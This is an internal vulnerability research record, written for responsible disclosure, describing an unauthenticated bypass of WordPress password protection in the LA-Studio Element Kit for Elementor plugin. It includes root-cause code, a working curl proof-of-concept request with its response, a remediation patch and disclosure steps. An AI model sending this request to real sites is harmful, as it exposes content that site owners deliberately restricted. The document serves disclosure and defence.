# Finding: Unauthenticated Password-Protected Content Disclosure — LA-Studio Element Kit for Elementor

> **INTERNAL RESEARCH RECORD — responsible disclosure. Do NOT publish externally until fixed / grace elapsed.**
> Second confirmed finding in this plugin (the first is the Contributor SSRF).

| | |
|---|---|
| Target | `lastudio-element-kit` (LA-Studio Element Kit for Elementor) |
| Version | 1.6.2 (latest at test) |
| Class | Broken Access Control — password-protection bypass / sensitive content disclosure (CWE-639 / CWE-284) |
| Access required | **Unauthenticated** |
| File | `includes/rest-api/template-helper.php` (`widget_callback`) via `includes/class-integration.php` (`ajax_get_elementor_widget`) |
| Est. severity | Medium — CVSS 3.1 5.3 `AV:N/AC:L/PR:N/UI:N/S:U/C:L/I:N/A:N` (drops to 3.7 Low if the required widget_id is treated as a real barrier → AC:H) |
| Status | **CONFIRMED** — dynamic PoC on local target |

## Summary

The plugin exposes an **unauthenticated** AJAX action (`elementor_widget`, registered with
`protected = false` on the `lakit_ajax` router, which is also bound to `wp_ajax_nopriv_lakit_ajax`)
that renders an individual Elementor widget from **any published post**. The renderer checks only
that the post is published — it never calls `post_password_required()` — so the content of a
**password-protected** page (which remains `post_status = publish`) is returned without the
password.

## Root cause

`includes/modules/ajax/manager.php` — the custom AJAX router verifies a nonce **only** for
`protected` actions (the global nonce check is commented out), and is registered for
unauthenticated callers:

```php
add_action('wp_ajax_nopriv_lakit_ajax', [ $this, 'handle_ajax_request' ] );
...
if(!empty($current_ajax_action['protected']) && !$this->verify_request_nonce()){ ...deny }
```

`includes/class-integration.php` registers the widget renderer as **not protected**:

```php
$ajax_manager->register_ajax_action( 'elementor_widget', [ $this, 'ajax_get_elementor_widget' ], false );
```

`includes/rest-api/template-helper.php::widget_callback()` gates only on publish status and
renders the widget — no password check:

```php
if( false === get_post_type($template_id) || 'publish' !== get_post_status($template_id) ){
    return $default;                     // password-protected pages ARE 'publish' -> pass
}
$doc_meta   = get_post_meta($template_id, '_elementor_data', true);
$widget_data = $this->find_widget_data(json_decode($doc_meta,true), $widget_id);
$widget = lastudio_kit()->elementor()->elements_manager->create_element_instance($widget_data);
$widget->print_element();                // renders protected content, no post_password_required()
```

The same publicly-accessible logic is also reachable via the REST endpoint
`elementor-widget` (base `permission_callback()` returns `true`).

## Proof of concept (confirmed on local target)

Setup: a published **page** with a post password and Elementor data containing a text widget
(id `rtwidget1`) with secret content `RT-PWBYPASS-PROOF-8842`.

- Direct access `GET /?page_id=13` (unauth) → WordPress password form; secret NOT shown. ✅ protected
- Unauthenticated bypass:

```
curl -s 'http://TARGET/wp-admin/admin-ajax.php' \
  --data-urlencode 'action=lakit_ajax' \
  --data-urlencode 'actions={"r1":{"action":"elementor_widget","data":{"template_id":13,"widget_id":"rtwidget1"}}}'
```

Response (no cookies, no nonce):
```json
{"success":true,"data":{"responses":{"r1":{"success":true,"code":200,"data":{
  "template_content":"...RT-PWBYPASS-PROOF-8842 this is protected secret content..."}}}}}
```

→ protected content disclosed to an unauthenticated user. Reproduced with
`poc/lastudio_pwbypass_poc.py`.

## Caveat / real-world exploitability

The request needs a valid Elementor `widget_id` (a ~7-char element id) from the target page.
That id is not attacker-chosen, so blind exploitation requires knowing/discovering it (e.g. the
page was public before being protected, cached copies, or the id reused in other rendered pages).
Hence AC is arguably High. A likely **id-free variant** exists via `ajax_get_elementor_template`'s
`dynamic_id` parameter (sets the global `$post` to an arbitrary id before rendering a published
`elementor_library` template that outputs post content) — not tested here; worth follow-up.

## Impact

Unauthenticated disclosure of content that the site owner explicitly restricted with a password
(the WordPress access-control boundary is bypassed).

## Remediation

In `widget_callback()` (and `callback()`), after resolving `$template_id`, enforce the post's
access controls before rendering:

```php
if ( post_password_required( $template_id ) ) {
    return $default_response;   // respect WordPress password protection
}
```

Also: default-deny the AJAX router (verify the nonce globally rather than per-`protected` flag)
and override the REST base `permission_callback()` instead of returning `true`.

## WPScan submission fields (this finding is in scope: Unauthenticated + Sensitive Data Disclosure)

- Title: `LA-Studio Element Kit for Elementor <= 1.6.2 - Unauthenticated Password Protected Content Disclosure`
- Vulnerability type: `SENSITIVE DATA DISCLOSURE`  (alt: `BYPASS` / `ACCESS CONTROLS`)
- Affected plugin: `lastudio-element-kit`
- Min Required Access: `Unauthenticated`
- PoC: the curl command above (+ setup notes)
- Request a CVE: yes

## Disclosure checklist
- [ ] Notify vendor (LA-Studio)
- [ ] Submit to WPScan / Patchstack (this one IS in Patchstack scope: Unauthenticated + Broken Access Control to sensitive object)
- [ ] Hold public PoC until fix / ~90-day grace
